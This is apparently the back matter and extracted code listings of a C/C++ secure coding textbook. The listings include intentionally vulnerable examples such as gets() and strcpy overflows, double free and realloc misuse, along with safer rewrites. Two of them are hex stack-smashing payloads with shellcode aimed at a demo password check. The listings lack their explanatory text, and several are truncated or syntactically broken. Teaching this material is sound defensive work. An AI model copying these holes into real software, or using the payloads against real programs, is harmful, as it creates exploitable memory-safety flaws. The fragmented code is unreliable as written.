  - decoders, as security hole, 33
  - encoding, 32–33, 33t
- UTF-16, 40

## V

- Valgrind tool, 219–221, 512
- Validation, 500。另请参阅 Input validation
- Variable-length arrays (VLAs), 150–151
- Variadic functions, 309–313, 344–346
- vasprintf() function, 340
- Vector registers, 357–358
- Vectored exception handling (VEH), 136–137
- Vectorization, 358
- VEH。参见 Vectored exception handling (VEH)
- Venema, Wietse, 502–503
- vfprintf() function, 314
- Viega, John, 498
- Virtual function(s), 131–132
- Virtual function table (VTBL), 132–133, 132f
- Virtual pointer (VPTR), 132–133, 132f
- Visibility, and thread safety, 370
- Visual C++, 26
  - /gs and function protection, 108–109
  - /gs flag, 503–504, 504f
  - security diagnostics, 507
  - stack canary implementation, 108
- Visual C++ 2012
  - autovectorizer, 358–359
  - loop pragma, 358
  - /Qpar compiler switch, 358
- Visual Studio
  - C4244 warning, 305
  - compiler-generated runtime checks, 106, 300
  - /gs flag, 504–505
  - /sdl switch, 505
  - stack buffer overrun detection, 108–109
- Visual Studio 2010, formatted output vulnerability, 326n
- VLAs。参见 Variable-length arrays (VLAs)
- volatile type qualifier, 366–368
- vprintf() function, 314
- VPTR (virtual pointer), 132–133, 132f
- vsnprintf() function, 314, 339–340
- vsprintf() function, 314
- VTBL (virtual function table), 132–133, 132f
- Vulnerability(ies), 21
  - in ActiveX controls, 515
  - buffer overflow, 117–118
  - concurrency, 399–401
    - DoS attacks in multicore DRAM systems, 399
    - in system call wrappers, 400–401
    - time-of-audit-to-time-of-use (TOATTOU), 401
    - time-of-check-to-time-of-use (TOCTTOU), 401
    - time-of-replacement-to-time-of-use (TORTTOU), 401
  - definition, 15
  - disclosure of, by hackers, 8–9
  - double-free, 157, 158, 160, 177–178。另请参阅 CVS server double-free
  - dlmalloc, 191–195
  - RtlHeap, 208–211
  - dynamic memory management, 222–224
  - in existing code, 495–496
  - file I/O
    - directory traversal, 432–435
    - path equivalence, 435–437
    - privilege escalation, 418
    - symlink-related, 438–439
    - time of check, time of use (TOCTOU), 451–453, 455
  - filtering out, in software development, 479–480
  - format string。参见 Format string vulnerability(ies)
  - formatted output
    - buffer overflow, 319–321
    - CDE ToolTalk, 348–349
    - crashing a program, 321–322
    - direct argument access, 335–337
    - Ettercap version NG-0.7.2, 349
    - internationalization, 331
    - output streams, 321
    - overwriting memory, 326–331
    - viewing memory content, 324–326, 325f
    - viewing stack content, 322–324, 323f
    - Washington University FTP daemon, 348
    - wide-character, 332
    - writing addresses in two words, 334–335
  - heap-based, 196–212
  - mitigation strategies, 212–222
  - integer, 283–288。另请参阅 Integer wraparound
    - conversion errors, 285
    - nonexceptional integer logic errors, 287–288
    - truncation errors, 285–287
  - intentional, 16
    - in Microsoft Office versus OpenOffice, 474, 475f
    - in programs, versus in systems and networks, 16
    - security flaws and, 15
  - string, 50–72, 117–118
- Vulnerability analyst, definition, 13
- Vulnerability reports, sources of, 11

## W

- W xor X。参见 W^X policy
- wall program, 422
- Warren, Henry S., 299
- Washington University FTP daemon, 348
- Watson, Robert, 400
- W32.Blaster.Worm, 1–5, 2f, 117
  - flawed logic exploited by, 5, 5f
- wchar_t, 30, 35, 39, 40
- wcslen(), 41
- -Wformat flag, 343
- -Wformat-nonliteral flag, 343
- -Wformat-security flag, 343
- Whitelisting, 111, 502–503
- Wide string(s), 33–34
  - sizing, 40–41
- Wide-character input/output functions, 408, 412
- Wide-character vulnerability, 332
- Widening-multiplication instruction, 271
- Win32
  - CRT memory functions, 197–198, 197f
  - heap memory API, 197, 197f
  - local, global memory API, 197, 197f
  - memory management APIs, 196, 197f
  - memory-mapped file API, 197f, 198
  - virtual memory API, 196–197, 197f
- Windows, 26
  - address space layout randomization, 112–113
  - process memory organization, 54, 55f
  - data declaration and, 123
- Wing, Jeannette, 517
- Worms, damage potential of, 4
- Wraparound, 229–231
- Wrappers, secure, 496
- Writing addresses in two words, 334–335
- Writing to feed memory
  - dlmalloc, 195–196
  - RtlHeap, 207–208
- WU-FTP, format string vulnerability, 319
- wu-ftpd vulnerability, 348
- W^X policy, 113–115, 140

## X

- XD (eXecute Disable) bit, 114
- Xfocus, 3
- XN (eXecute Never) bit, 114

## Y

- Yu, Fang, et al., symbolic string verification technique, 306

## Z

- zzuf tool, 514, 514n

## Testing conformance to the CERT® secure coding standards

Software developers are often faced with the challenge of reconciling code quality with time and budget constraints. Ensuring that code conforms to the CERT® secure coding standards represents a significant investment that may be difficult to justify.

Let us help to ease the burden. Using our Source Code Analysis Laboratory (SCALe), we can test your source code for conformance to CERT secure coding standards. This process offers you a variety of benefits:

- You don't have to dedicate time and resources to analyzing the code yourself.
- If your software system passes conformance testing, you will be authorized to promote that version with the CERT Conformance Tested seal.
- Your conforming system will be listed in our online registry of certificates.
- You and your customers can feel confident in the quality of your code.

![](img/306ff08bf9633cc820247ee762b7c9da_371_0.png)

For more information about our work, visit the secure coding area of the CERT website: www.cert.org/secure-coding





```c
void clear(int array[]) {
    for (size_t i = 0; i < sizeof(array) / sizeof(array[0]); ++i) {
        array[i] = 0;
    }
}

void dowork(void) {
    int dis[12];

    clear(dis);
    /* ... */
}
```

```c
size_t len;
char cstr[] = "char string";
signed char scstr[] = "signed char string";
unsigned char ucstr[] = "unsigned char string";

len = strlen(cstr);
len = strlen(scstr); /* warns when char is unsigned */
len = strlen(ucstr); /* warns when char is signed */
```

```c
wchar_t wide_str1[] = L"0123456789";
wchar_t *wide_str2 = (wchar_t *)malloc(strlen(wide_str1) + 1);
if (wide_str2 == NULL) {
/* handle error */
/* ... */
free(wide_str2);
wide_str2 = NULL;
```

```c
wchar_t wide_str1[] = L"0123456789";
wchar_t *wide_str3 = (wchar_t *)malloc(wcslen(wide_str1) + 1);
if (wide_str3 == NULL) {
/* handle error */
/* ... */
free(wide_str3);
wide_str3 = NULL;
```

```c
wchar_t wide_str1[] = L"0123456789";
wchar_t *wide_str2 = (wchar_t *)malloc(
(wcslen(wide_str1) + 1) * sizeof(wchar_t)
);
if (wide_str2 == NULL) {
/* handle error */
/* ... */
free(wide_str2);
wide_str2 = NULL;
```

```c
#include <stdio.h>
#include <stdlib.h>

void get_y_or_n(void) {
    char response[8];
    puts("Continue? [y] n: ");
    gets(response);
    if (response[0] == 'n')
        exit(0);
    return;
}
```

```c
char *gets(char *dest) {
    int c = getchar();
    char *p = dest;
    while (c != EOF && c != '\n') {
        *p++ = c;
        c = getchar();
    }
    *p = '\0';
    return dest;
}
```

```c
int main(int argc, char *argv[]) {
/* ...*/
}
```

```c
int main(int argc, char *argv[]) {
/* ... */
char prog_name[128];
strcpy(prog_name, argv[0]);
/* ... */
}
```

```c
int main(int argc, char *argv[]) {
/* Do not assume that argv[0] cannot be null */
const char * const name = argv[0] ? argv[0] : "";
char *prog_name = (char *)malloc(strlen(name) + 1);
if (prog_name != NULL) {
strcpy(prog_name, name);
}
else {
/* Failed to allocate memory - recover */
/* ... */
}
```

```cpp
#include <iostream>

int main(void) {
    char buf[12];

    std::cin >> buf;
    std::cout << "echo: " << buf << '\n';
}
```

```cpp
#include <iostream>
int main(void) {
    char buf[12];

    std::cin.width(12);
    std::cin >> buf;
    std::cout << "echo: " << buf << '\n';
}
```

```c
#include <string.h>
#include <stdio.h>
#include <stdlib.h>

int main(void) {
  char s1[] = "012345678";
  char s2[] = "0123456789";
  char *dest;
  int i;

  strcpy_s(s1, sizeof(s2), s2);
  dest = (char *)malloc(strlen(s1));
  for (i=1; i <= 11; i++) {
    dest[i] = s1[i];
  }

  dest[i] = '\0';
  printf("dest = %s", dest);
}
```

```c
size_t i;
char ntbs[16];
/* ... */
for (i = 0; i < sizeof(ntbs); ++i) {
if (ntbs[i] == '\0') break;
/* ... */
}
```

```c
int main(void) {
char a[16];
char b[16];
char c[16];
strncpy(a, "0123456789abcdef", sizeof(a));
strncpy(b, "0123456789abcdef", sizeof(b));
strcpy(c, a);
/* ... */
}
```

```c
char ntbs[NTBS_SIZE];

strncpy(ntbs, source, sizeof(ntbs)-1);
ntbs[sizeof(ntbs)-1] = '\0';
```

```c
int main(int argc, char *argv[]) {
  int i = 0;
  char buff[128];
  char *arg1 = argv[1];
  if (argc == 0) {
    puts("No arguments");
    return EXIT_FAILURE;
  }
  while (arg1[i] != '\0') {
    buff[i] = arg1[i];
    i++;
  }
  buff[i] = '\0';
  printf("buff = %s\n", buff);
  exit(EXIT_SUCCESS);
}
```

```c
bool IsPasswordOK(void) {
  char Password[12];

  gets(Password);
  return 0 == strcmp(Password, "goodpass");
}

int main(void) {
  bool PwStatus;

  puts("Enter password:");
  PwStatus = IsPasswordOK();
  if (PwStatus == false) {
    puts("Access denied");
    exit(-1);
  }
}
```

```c
void foo(int, char *); // function prototype

int main(void) {
  int MyInt=1; // stack variable located at ebp-8
  char *MyStrPtr="MyString"; // stack var at ebp-4
  /* ... */
  foo(MyInt, MyStrPtr); // call foo function

  mov eax, [ebp-4]
  push eax # Push 2nd argument on stack
  mov ecx, [ebp-8] # Push 1st argument on stack
  push ecx # Push the return address on stack and
  call foo # jump to that address

  add esp, 8
  /* ... */
}
```

```c
void foo(int i, char *name) {
char LocalChar[24];
int LocalInt;
push ebp # Save the frame pointer.
mov ebp, esp # Frame pointer for subroutine is set to the
# current stack pointer.
sub esp, 28 # Allocates space for local variables.
/* ... */
```

```c
/* ... */
return;
mov esp, ebp # Restores the stack pointer.
pop ebp # Restores the frame pointer.
ret # Pops the return address off the stack
# and transfers control to that location.
}
```

```
  /* buf[12] */
  00 00 00 00
  00 00 00 00
  00 00 00 00

  /* %ebp */
  00 00 00 00

  /* return address */
  78 fd ff bf

  /* "/usr/bin/cal" */
  2f 75 73 72
  2f 62 69 6e
  2f 63 61 6c
  00 00 00 00

  /* null pointer */
  74 fd ff bf

  /* NULL */
  00 00 00 00

  /* exploit code */
  b0 0b         /* mov    $0xb, %eax */
  8d 1c 24      /* lea    (%esp), %ebx */
  8d 4c 24 f0   /* lea    -0x10(%esp), %ecx */
  8b 54 24 ec   /* mov    -0x14(%esp), %edx */
  cd 50         /* int    $0x50 */
```

```c
char buffer[128];

_Bool IsPasswordOK(void) {
    char Password[12];

    fgets(buffer, sizeof(buffer), stdin);
    if (buffer[ strlen(buffer) - 1] == '\n')
        buffer[ strlen(buffer) - 1] = 0;

    strcpy(Password, buffer);
    return 0 == strcmp(Password, "goodpass");
}

int main(void) {
    _Bool PwStatus;

    puts("Enter password:");
    PwStatus = IsPasswordOK();
    if (!PwStatus) {
        puts("Access denied");
        exit(-1);
    }
    else
        puts("Access granted");
    return 0;
}
```

```
000: 31 32 33 34 35 36 37 38 39 30 31 32 33 34 35 36 1234567890123456
010: 37 38 39 30 31 32 33 34 04 fc ff bf 78 78 78 78 78 78901234....xxxx
020: 31 c0 a3 23 fc ff bf b0 0b bb 27 fc ff bf b9 1f 1.#........'
030: fc ff bf 8b 15 23 fc ff bf cd 80 ff f9 ff bf 31 .....#.......'...1
040: 31 31 31 2f 75 73 72 72 62 69 6e 63 61 6c 111/usr/bin/cal.
```

```c
#include <string.h>

int get_buff(char *user_input, size_t size){
  char buff[40];
  memcpy(buff, user_input, size);
  return 0;
}

int main(void) {
  /* ... */
  get_buff(tainted_char_array, tainted_size);
  /* ... */
}
```

```c
#define __STDC_WANT_LIB_EXT1__ 1
#include <stdio.h>
#include <stdlib.h>

void get_y_or_n(void) {
    char response[8];
    size_t len = sizeof(response);
    puts("Continue? [y] n: ");
    gets_s(response, len);
    if (response[0] == 'n')
        exit(0);
}
```

```c
#define __STDC_WANT_LIB_EXT1__ 1
#include <stdio.h>
#include <stdlib.h>

void get_y_or_n(void) {
    char response[8];
    size_t len = sizeof(response);

    puts("Continue? [y] n: ");
    if ((gets_s(response, len) == NULL) || (response[0] == 'n')) {
        exit(0);
    }
}

int main(void) {
    constraint_handler_t oconstraint =
        set_constraint_handler_s(ignore_handler_s);
    get_y_or_n();
}
```

```c
#define __STDC_WANT_LIB_EXT2__ 1
#include <stdio.h>
#include <stdlib.h>

void get_y_or_n(void) {
    char *response = NULL;
    size_t len;

    puts("Continue? [y] n:");
    if ((getline(&response, &len, stdin) < 0) ||
        (len && response[0] == 'n')) {
        free(response);
        exit(0);
    }
    free(response);
}
```


FILE *fmemopen(
void * restrict buf, size_t size, const char * restrict mode
);
FILE *open_memstream(
char ** restrict bufp, size_t * restrict sizep
);

```c
#include <stdio.h>

int main(void) {
    char *buf;
    size_t size;
    FILE *stream;

    stream = open_memstream(&buf, &size);
    if (stream == NULL) { /* handle error */ };
    fprintf(stream, "hello");
    fflush(stream);
    printf("buf = '%s', size = %zu\n", buf, size);
    fprintf(stream, ", world");
    fclose(stream);
    printf("buf = '%s', size = %zu\n", buf, size);
    free(buf);
    return 0;
}
```

```cpp
#include <iostream>
#include <string>
using namespace std;

int main(void) {
    string str;

    cin >> str;
    cout << "str 1: " << str << '\n';
}
```

```cpp
string::iterator i;
for (i = str.begin(); i != str.end(); ++i) {
    cout << *i;
}
```

```cpp
char input[];
string email;
string::iterator loc = email.begin();
// copy into string converting "'" to " "
for (size_t i=0; i < strlen(input); i++) {
    if (input[i] != '.') {
        email.insert(loc++, input[i]); // invalid iterator
    }
    else email.insert(loc++, ' '); // invalid iterator
}
```

```cpp
char input[];
string email;
string::iterator loc = email.begin();
// copy into string converting "," to " "
for (size_t i = 0; i < strlen(input); ++i) {
  if (input[i] != ';') {
    loc = email.insert(loc, input[i]);
  }
  else loc = email.insert(loc, ' ');
  ++loc;
}
```

```cpp
string bs("01234567");
try {
  size_t i = f();
  bs.at(i) = '\0';
}
catch (out_of_range& oor) {
  cerr << "Out of Range error: " << oor.what() << '\n';
}
```

```c
char buf[LINE_MAX];
int ch;
char *p;
if (fgets(buf, sizeof(buf), stdin)) {
/* fgets succeeds, scan for newline character */
p = strchr(buf, '\n');
if (p) {
*p = '\0';
}
else {
/* newline not found, flush stdin to end of line */
while (((ch = getchar()) != '\n')
&& !feof(stdin)
&& !ferror(stdin)
);
};
}
else {
/* fgets failed, handle error */
}
```

```c
char buf[BUFSIZ];
int ch;
int index = 0;
int chars_read = 0;

while (((ch = getchar()) != '\n')
    && !feof(stdin)
    && !ferror(stdin))
{
    if (index < BUFSIZ-1) {
        buf[index++] = (unsigned char)ch;
    }
    chars_read++;
} /* end while */
buf[index] = '\0'; /* null-terminate */
if (feof(stdin)) {
    /* handle EOF */
}
if (ferror(stdin)) {
    /* handle error */
}
if (chars_read > index) {
    /* handle truncation */
}
```

```c
char buf[BUFSIZ];

if (gets_s(buf, sizeof(buf)) == NULL) {
/* handle error */
}
```

```c
int ch;
char *p;
size_t buffer_size = 10;
char *buffer = malloc(buffer_size);
ssize_t size;

if ((size = getline(&buffer, &buffer_size, stdin)) == -1) {
    /* handle error */
    } else {
    p = strchr(buffer, '\n');
    if (p) {
    *p = '\0';
    } else {
    /* newline not found, flush stdin to end of line */
    while (((ch = getchar()) != '\n')
        && !feof(stdin)
        && !ferror(stdin)
        );
    }
}

/* ... work with buffer ... */

free(buffer);
```

```c
dest = (char *)malloc(strlen(source) + 1);
if (dest) {
  strcpy(dest, source);
} else {
  /* handle error */
  ...
}
```

```c
size_t strlcpy(char *dst, const char *src, size_t size);
size_t strlcat(char *dst, const char *src, size_t size);
```

```c
errno_t strcpy_s(
char * restrict s1, rsize_t s1max, const char * restrict s2
);
```

```c
errno_t strcpy_s(
  char * restrict s1,
  rsize_t s1max,
  const char * restrict s2
  )
  {
  errno_t rc = -1;
  const char *msg;
  rsize_t s2len = strnlen_s(s2, s1max);
  // Verify runtime constraints
  if ((s1 != NULL) && (s2 != NULL)
      && (s1max <= RSIZE_MAX)
      && (s1max != 0)
      && (s2len <= s1max - 1)
      && !overlap(s1, s1max, s2, s2len)) // s1 s2 no overlap
  {
    while (*s1++ = *s2++);
    rc = 0;
  }
  // Runtime constraints violated, make dest string empty
  if ((s1 != NULL) && (s1max > 0) && (s1max <= RSIZE_MAX)) {
    s1[0] = '\0';
  }
  // Now call the handler
  _rtc_fail(__func__, msg, NULL);
  return(rc);
  }
```

```c
char *strncpy(
char * restrict s1, const char * restrict s2, size_t n
);
```

```c
strncpy(dest, source, dest_size - 1);
dest[dest_size - 1] = '\0';
```

```c
char *strncat(
char * restrict s1, const char * restrict s2, size_t n
);
```

```c
strncpy(record, user, MAX_STRING_LEN - 1);
strncat(record, cpw, MAX_STRING_LEN - 1);
```

```c
errno_t strncpy_s(
char * restrict s1,
rsize_t s1max,
const char * restrict s2,
rsize_t n
);
```

```c
char src1[100] = "hello";
char src2[7] = {'g', 'o', 'o', 'd', 'b', 'y', 'e'};
char dst1[6], dst2[5], dst3[5];
errno_t r1, r2, r3;
```

```c
errno_t strncat_s(
char * restrict s1,
rsize_t s1max,

const char * restrict s2,
rsize_t n
);
```

```c
strncat_s(dest, sizeof dest, src, sizeof dest - strnlen_s(dest, sizeof dest) - 1);
```

```c
void f(const char *arg) {
  char buff[100];
  if (strlen(arg) >= sizeof(buff)) {
    abort();
  }

  strcpy(buff, arg);
  /* ... */
}
```

```c
struct V { char buf1[10]; int b; char buf2[10]; } var;
void *ptr = &var.b;
```

| 函数 | 函数 | 函数 | 函数 | 函数 |
|----------|----------|----------|----------|----------|
| memcpy() | strcpy() | strcat() | sprintf() | vsprintf() |
| memmove() | strncpy() | strncat() | snprintf() | vsnprintf() |
| memset() | fprintf() | vfprintf() | printf() | vprintf() |

```c
__attribute__ ((__nothrow__)) memcpy(
void * __restrict __dest,
__const void * __restrict __src,
size_t __len
)
{
return __memcpy_chk(
__dest, __src, __len, __builtin_object_size(__dest, 0)
);
}
```

```c
char dest[BUFFER_SIZE];
char *src = /* valid pointer */;
size_t src_end = __builtin_object_size(src, 0);
if (src_end == (size_t) -1 && /* don't know if src is too big */
    strlen(src) < BUFFER_SIZE) {
    strcpy(dest, src);
} else if (src_end <= BUFFER_SIZE) {
    strcpy(dest, src);
} else {
    /* src would overflow dest */
}
```

```c
char *__builtin_strcpy_chk(char *dest, const char *src,
size_t dest_end)
```

```c
BOOL __cdecl EnableNX(void) {
    HMODULE hK = GetModuleHandleW(L"KERNEL32.DLL");
    BOOL (WINAPI *pfnSetDEP)(DWORD);

    *(FARPROC *) &pfnSetDEP =
        GetProcAddress(hK, "SetProcessDEPPolicy");
    if (pfnSetDEP)
        return (*pfnSetDEP)(PROCESS_DEP_ENABLE);
    return(FALSE);
}
```

```c
PVOID pBuff = VirtualAlloc(NULL,4096,MEM_COMMIT,PAGE_READWRITE);
if (pBuff) {
// Copy executable ASM code to buffer
memcpy_s(pBuff, 4096);

// Buffer is ready so mark as executable and protect from writes
DWORD dwOldProtect = 0;
if (!VirtualProtect(pBuff,4096,PAGE_EXECUTE_READ,&dwOldProtect)
) {
// error
} else {
// Call into pBuff
}
VirtualFree(pBuff,0,MEM_RELEASE);
}
```

```c
char *substring_before(char *s, size_t n, char c) {
for (int i = 0; i < n; ++i)
    if (s[i] == c) {
        s[i] = '\0';
        return s;
    }
s[0] = '\0';
return s;
}
```

```c
static int GLOBAL_INIT = 1; /* data segment, global */
static int global_uninit; /* BSS segment, global */

int main(int argc, char **argv) { /* stack, local */
  int local_init = 1; /* stack, local */
  int local_uninit; /* stack, local */
  static int local_static_init = 1; /* data seg, local */
  static int local_static_uninit; /* BSS segment, local */
  /* storage for buff_ptr is stack, local */
  /* allocated memory is heap, local */
  int *buff_ptr = (int *)malloc(32);
}



```c
1 void good_function(const char *str) {...}
2 int main(int argc, char *argv[]) {
3   static char buff[BUFSIZE];
4   static void (*funcPtr)(const char *str);
5   funcPtr = &good_function;
6   strncpy(buff, argv[1], strlen(argv[1]));
7   (void)(*funcPtr)(argv[2]);
8 }
```

```c
void foo(void * arg, size_t len) {
    char buff[100];
    long val = ....;
    long *ptr = ...;
    memcpy(buff, arg, len);
    *ptr = val;
    ...
    return;
}
```

```c
01 void good_function(const char *str) {
02     printf("%s", str);
03 }
04
05 int main(void) {
06     static void (*funcPtr)(const char *str);
07     funcPtr = &good_function;
08     (void)(*funcPtr)("hi ");
09     good_function("there!\n");
10     return 0;
11 }
```

(void)(*funcPtr)("hi");
00424178 mov esi, esp
0042417A push offset string "hi" (46802Ch)
0042417F call dword ptr [funcPtr (478400h)]
00424185 add esp, 4
00424188 cmp esi, esp

good_function("there!\n");
0042418F push offset string "there!\n" (468020h)
00424194 call good_function (422479h)
00424199 add esp, 4

% objdump --dynamic-reloc test-prog
格式:  文件格式 elf32-i386

## 动态重定位记录

| 偏移量 | 类型 | 值 |
|---|---|---|
| 08049bc0 | R_386_GLOB_DAT | __gmon_start__ |
| 08049ba8 | R_386_JUMP_SLOT | __libc_start_main |
| 08049bac | R_386_JUMP_SLOT | strcat |
| 08049bb0 | R_386_JUMP_SLOT | printf |
| 08049bb4 | R_386_JUMP_SLOT | exit |
| 08049bb8 | R_386_JUMP_SLOT | printf |
| 08049bbc | R_386_JUMP_SLOT | strcpy |

```c
01 #include <stdio.h>
02 #include <stdlib.h>
03
04 static void create(void) __attribute__ ((constructor));
05 static void destroy(void) __attribute__ ((destructor));
06
07 int main(void) {
08 printf("create: %p.\n", create);
09 printf("destroy: %p.\n", destroy);
10 exit(EXIT_SUCCESS);
11 }
12
13 void create(void) {
14 puts("create called.\n");
15 }
16
17 void destroy(void) {
18 puts("destroy called.");
19 }
```

% objdump -s -j .dtors dtors

dtors:     文件格式 elf32-i386

节 .dtors 的内容:
804959c ffffffff b8830408 00000000

```cpp
01 class a {
02 public:
03 void f(void) {
04 cout << "base f" << '\n';
05 };
06
07 virtual void g(void) {
08 cout << "base g" << '\n';
09 };
10 };
11
12 class b: public a {
13 public:
14 void f(void) {
15 cout << "derived f" << '\n';
16 };
17
18 void g(void) {
19 cout << "derived g" << '\n';
20 };
21 };
22
23 int main(void) {
24 a *my_b = new b();
25 my_b->f();
26 my_b->g();
27 return 0;
28 }
```

```c
01 char *glob;
02 void test(void) {
03
04     printf("%s", glob);
05 }
06
07 int main(void) {
08     atexit(test);
09     glob = "Exiting.\n";
10 }
```

(gdb) b main
断点 1 在 0x80483f6: 文件 atexit.c, 第 6 行。
(gdb) r
启动程序: /home/rcs/book/dtors/atexit

断点 1, main (argc=1, argv=0xbffff744) 在 atexit.c:6
6           atexit(test);
(gdb) next
7           glob = "Exiting.\n";
(gdb) x/12x __exit_funcs
0x42130ee0 <_init>:   0x00000000  0x00000003  0x00000004  0x4000c660
0x42130ef0 <_init+16>:        0x00000000  0x00000000  0x00000004  0x0804844c
0x42130f00 <_init+32>:        0x00000000  0x00000000  0x00000004  0x080483c8
(gdb) x/4x 0x4000c660
0x4000c660 <_dl_fini>:        0x57e58955  0x5ce85356  0x81000054  0x0091c1c3
(gdb) x/3x 0x08048484c
0x8048484c <__libc_csu_fini>: 0x53e58955  0x9510b850  0x102d0804
(gdb) x/8x 0x080483c8
0x80483c8 <test>:     0x83e58955  0xec8308ec  0x2035ff08  0x68080496

```c
01 #include <setjmp.h>
02 jmp_buf buf;
03 void g(int n);
04 void h(int n);
05 int n = 6;
06
07 void f(void) {
08 setjmp(buf);
09 g(n);
10 }
11
12 void g(int n) {
13 h(n);
14 }
15
16 void h(int n){
17 longjmp(buf, 2);
18 }
```

```c
01 typedef int __jmp_buf[6];
02
03 #define JB_BX 0
04 #define JB_SI 1
05 #define JB_DI 2
06 #define JB_BP 3
07 #define JB_SP 4
08 #define JB_PC 5
09 #define JB_SIZE 24
10
11 typedef struct __jmp_buf_tag {
12 __jmp_buf __jmpbuf;
13 int __mask_was_saved;
14 sigset_t __saved_mask;
15 } jmp_buf[1];
```

```asm
longjmp(env, i)
movl i, %eax /* return i */
movl env.__jmpbuf[JB_BP], %ebp
movl env.__jmpbuf[JB_SP], %esp
jmp (env.__jmpbuf[JB_PC])
```

```c
1 try {
2     // Do stuff here
3 }
4 catch(...){
5     // Handle exception here
6 }
7 __finally {
8     // Handle cleanup here
9 }
```

```asm
1 _EXCEPTION_REGISTRATION struc
2     prev dd ?
3     handler dd ?
4 _EXCEPTION_REGISTRATION ends
```

```asm
1 push ebp
2 mov ebp, esp
3 and esp, 0FFFFFFF8h
4 push 0FFFFFFFh
5 push ptr [Exception_Handler]
6 mov eax, dword ptr fs:[00000000h]
7 push eax
8 mov dword ptr fs:[0], esp
```

```c
#include <stdio.h>
void (*()) encode_pointer(void(*pf)());
```

```c
#include <stdio.h>
void (*()) decode_pointer(void(*epf)());
```

```c
// allocate 16-byte aligned data
float *array = (float *)aligned_alloc(16, ARR_SIZE * sizeof(float));
```

```c
1 size_t alignment = alignof(char);
2 size_t size = sizeof(int) * alignment;
3 int *p = aligned_alloc(alignment, size);
4 *p = 5;
```

```c
01 /* return y = A x */
02 int *matvec(int **A, int *x, int n) {
03   int *y = malloc(n * sizeof(int));
04   int i, j;
05
06   for (i = 0; i < n; i++)
07     for (j = 0; j < n; j++)
08       y[i] += A[i][j] * x[j];
09
10   return y;
11 }
```

```c
01 int *create_int_array(size_t nelements_wanted) {
02 int *i_ptr = (int *)malloc(sizeof(int) * nelements_wanted);
03 if (i_ptr != NULL) {
04 memset(i_ptr, 0, sizeof(int) * nelements_wanted);
05 }
06 else {
07 return NULL;
08 }
09 return i_ptr;
10 }
```

```c
1 signal_info * start = malloc(num_of_records * sizeof(signal_info));
2 signal_info * point = (signal_info *)start;
3 point = start + temp_num - 1;
4 memcpy(point->sig_desc, tmp2, strlen(tmp2));
5 /* ... */
```

```c
01 signal_info *start = malloc(num_of_records * sizeof(signal_info));
02 if (start == NULL) {
03 /* handle allocation error */
04 }
05 else {
06 signal_info *point = (signal_info *)start;
07 point = start + temp_num - 1;
08 memcpy(point->sig_desc, tmp2, strlen(tmp2));
09 /* ... ... */
10 }
```

```c
png_charp chunkdata;
chunkdata = (png_charp)png_malloc(png_ptr, length + 1);
```

```c
for (p = head; p != NULL; p = p->next)
free(p);
```

```c
for (p = head; p != NULL; p = q) {
    q = p->next;
    free(p);
}
```

```c
1 x = malloc(n * sizeof(int));
2 /* access memory referenced by x */
3 free(x);
4
5 y = malloc(n * sizeof(int));
6 /* access memory referenced by y */
7 free(x);
```

```c
1 int f(void) {
2   char *text_buffer = (char *)malloc(BUFSIZ);
3   if (text_buffer == NULL) {
4     return -1;
5   }
6
7   return 0;
8 }
```

```c
1 char *p2;
2 char *p = malloc(100);
3 ...
4 if ((p2 = realloc(p, nsize)) == NULL) {
5     if (p) free(p);
6
7     p = NULL;
8     return NULL;
9 }
p = p2;
```

```c
1 errno = 0;
2 p2 = realloc(p, size);
3 if (p2 == NULL) {
4     if (errno == ENOMEM) {
5         free(p);
6     }
7     return;
8 }
```

```c
1 char *p2;
2 char *p = malloc(100);
3 ...
4 if ((nsize == 0) || (p2 = realloc(p, nsize)) == NULL) {
5 free(p);
6 p = NULL;
7 return NULL;
8 }
9 p = p2;
```

```c
int* i1 = new int(); // initialized
int* i2 = new int; // uninitialized
```

```cpp
1 void* operator new(std::size_t);
2 void* operator new[](std::size_t);
3 void operator delete(void*);
4 void operator delete[](void*);
```

```cpp
new (place) type
new (place) type (initialization list)
```

```cpp
void *addr = reinterpret_cast<void *>(0x00FE0000);
Register *rp = new (addr) Register;
/* ... */
rp->Register(); // correct
```

```cpp
1 int *pn;
2 try {
3 pn = new int;
4 }
5 catch (std::bad_alloc) {
6 // handle failure from new
7 }
8 *pn = 5;
9 /* ... */
```

```cpp
class intHandle {
public:
    explicit intHandle(int *anInt)
    : i_(anInt) { // acquire resource
    }
    ~intHandle()
    { delete i_; } // release resource
    intHandle &operator =(const int i) {
        *i_ = i;
        return *this;
    };
    int *get()
    { return i_; } // access resource
private:
    intHandle(const intHandle&) = delete;
    void operator=(const intHandle&) = delete;
    int *i_;
};

void f(void) {
    intHandle ih( new int );
    ih = 5;
    /* ... */
}
```




```cpp
01 #include <iostream>
02 #include <new>
03 #include <climits>
04
05 int main(void) {
06     int negative = -1;
07     int small = 1;
08     int large = INT_MAX;
09     try {
10         new int[negative]; // negative size
11     } catch(const std::bad_array_new_length &e) {
12         std::cout << e.what() << '\n';
13     }
14     try {
15         new int[small]{1, 2, 3}; // too many initializers
16     } catch(const std::bad_array_new_length &e) {
17         std::cout << e.what() << '\n';
18     }
19     try {
20         new int[large][100000]; // too large
21     } catch(const std::bad_array_new_length &e) {
22         std::cout << e.what() << '\n';
23     }
24 }
```

```cpp
extern void myNewHandler();
void someFunc() {
    std::new_handler origHandler =
        std::set_new_handler(myNewHandler);
    // allocate some memory...
    // restore previous new handler
    std::set_new_handler(origHandler);
}
```

```cpp
void operator delete(void *);
void operator delete(void *, size_t);

void operator delete[](void *);
void operator delete[](void *, size_t);
```

```cpp
1 int* p = new int;
2 p+=10;
3 // ... collector may run here ...
4 p=10;
5 *p = 10; // can we be sure that the int is still there?
```

```cpp
int f() {
    int *p = new int();
    int *q = (int *)((intptr_t)p ^ 0x555);
a:
    q = (int *)((intptr_t)q ^ 0x555);
    return *q;
}
```

```cpp
namespace std {
  enum class pointer_safety { relaxed, preferred, strict };
  pointer_safety get_pointer_safety();
}
```

```cpp
namespace std {
  void declare_reachable(void *p);

  template <class T> T *undeclare_reachable(T *p);

}
```

```cpp
std::declare_reachable(p);
p = (foo *)((intptr_t)p ^ 0x5555);
// p is disused here.
p = std::undeclare_reachable((foo *)((intptr_t)p ^ 0x5555));
// p is once again safely derived here and can
// be dereferenced.
```

```cpp
namespace std {
    void declare_no_pointers(char *p, size_t n);
    void undeclare_no_pointers(char *p, size_t n);
}
```

```cpp
int *ip = new int;
if (ip) { // condition always true
  ...
}
else {
  // will never execute
}
```

```cpp
1 int *ip = new int(12);
2 ...
3 free(ip); // wrong!
4 ip = static_cast<int *>(malloc(sizeof(int)));
5 *ip = 12;
6 ...
7 delete ip; // wrong!
```

```cpp
string *sp = static_cast<string *>
(operator new(sizeof(string)));
